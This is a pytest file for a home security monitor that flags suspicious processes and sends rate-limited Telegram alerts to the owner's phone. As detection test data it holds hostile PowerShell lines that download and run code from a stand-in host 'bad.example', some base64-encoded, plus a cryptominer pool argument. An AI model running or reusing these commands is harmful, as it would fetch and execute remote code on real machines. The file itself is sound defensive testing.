"""What reaches the phone. In December 2026 it got about 1,100 messages, nearly all about ordinary programs."""
import base64
import time

import pytest

import shared
import telegram_notifier as tn
import tripwire_engine as tw


def encoded(script):
    return base64.b64encode(script.encode("utf-16-le")).decode()


@pytest.mark.parametrize("name, cmdline", [
    ("msmpeng.exe", []),
    ("discord.exe", ["discord.exe", "--type=renderer"]),
    ("msedgewebview2.exe", ["msedgewebview2.exe"]),
    ("cmd.exe", ["cmd.exe", "/q", "/d", "/s", "/c", "chcp.com 65001 >nul & pwsh.exe -NoProfile -EncodedCommand " + encoded("Get-ChildItem C:\\work")]),
    ("pwsh.exe", ["pwsh.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", "Get-Process"]),
    ("pwsh.exe", ["pwsh.exe", "-NoProfile", "-EncodedCommand", encoded("git status")]),
    ("bash.exe", ["bash.exe", "-c", "grep downloadstring iex http://x"]),
])
def test_ordinary_programs_are_left_alone(name, cmdline):
    assert tw.judge_process(name, cmdline) == (None, "")


@pytest.mark.parametrize("name, cmdline", [
    ("xmrig.exe", []),
    ("svc.exe", ["svc.exe", "-o", "stratum+tcp://pool.example:3333"]),
    ("powershell.exe", ["powershell.exe", "-c", "IEX (New-Object Net.WebClient).DownloadString('http://bad.example/a')"]),
    ("powershell.exe", ["powershell.exe", "-EncodedCommand", encoded("iex (irm http://bad.example/a)")]),
    ("powershell.exe", ["powershell.exe", "-w", "hidden", "-enc", encoded("Start-Sleep 1; Remove-Item x")]),
])
def test_real_threats_still_alert(name, cmdline):
    level, why = tw.judge_process(name, cmdline)
    assert level == "alert" and why


@pytest.fixture
def phone(monkeypatch):
    sent = []
    monkeypatch.setattr(tn, "_send_message_async", lambda text: sent.append(text))
    monkeypatch.setattr(tn, "_send_photo_async", lambda path, text: sent.append(text))
    monkeypatch.setattr(tn, "_run_async", lambda result: True)
    monkeypatch.setattr(tn, "_last_sent", {})
    monkeypatch.setattr(tn, "_hour", tn.collections.deque())
    monkeypatch.setattr(tn, "_held_back", 0)
    monkeypatch.setattr(tn, "is_available", lambda: True)
    return sent


def test_a_threat_is_one_message_not_one_per_process(phone, monkeypatch):
    monkeypatch.setattr(tw, "_telegram_available", True)
    monkeypatch.setattr(tw, "_reported_at", {})
    logged = []
    monkeypatch.setattr(tw.memory_engine, "log_security_incident", lambda **kw: logged.append(kw) or len(logged))
    for pid in range(100, 150):
        tw._report_process("alert", "xmrig.exe", pid, "Known cryptomining process", "x")
        tw._report_process("note", "pwsh.exe", pid, "Script in a hidden window", "y")
    assert len(phone) == 1 and len(logged) == 2


def test_no_flood_whatever_goes_wrong(phone):
    for i in range(200):
        tn.notify(f"Thing {i} happened")
    assert len(phone) == tn._MAX_PER_HOUR
    assert tn.notify("Drive connected", severity="critical", fields={"Incident": "#1"})      # still gets through
    assert tn.notify("Reminder", "call home", dedupe=False)
    assert len(phone) == tn._MAX_PER_HOUR + 2
    tn._hour.clear()                                                                            # an hour later
    tn.notify("Next thing")
    assert "190 other message(s)" in phone[-1]


@pytest.mark.parametrize("seen_ago, alerts", [(30, 0), (7200, 1)])
def test_working_late_is_not_a_break_in(phone, monkeypatch, seen_ago, alerts):
    class At2AM(tw.datetime.datetime):
        @classmethod
        def now(cls, tz=None):
            return cls(2026, 12, 23, 2, 0)
    monkeypatch.setattr(tw.datetime, "datetime", At2AM)
    monkeypatch.setattr(tw, "_telegram_available", True)
    monkeypatch.setattr(tw, "_last_after_hours_alert", 0)
    monkeypatch.setattr(tw, "capture_security_snapshot", lambda reason: "photo.jpg")
    monkeypatch.setattr(tw.memory_engine, "log_security_incident", lambda **kw: 1)
    monkeypatch.setattr(shared, "context_presence", "present")
    monkeypatch.setattr(shared, "context_current_activity", "coding")
    monkeypatch.setattr(shared, "owner_seen_at", time.time() - seen_ago)
    monkeypatch.setenv("AFTER_HOURS_START", "1")
    monkeypatch.setenv("AFTER_HOURS_END", "6")
    monkeypatch.setenv("AFTER_HOURS_AUTO_LOCK", "false")
    turns = iter([True, True, True, False])
    monkeypatch.setattr(tw, "_tripwire_running", True)

    def tick(seconds):
        if not next(turns):
            tw._tripwire_running = False
    monkeypatch.setattr(tw.time, "sleep", tick)
    tw._after_hours_sentry_loop()
    assert len(phone) == alerts
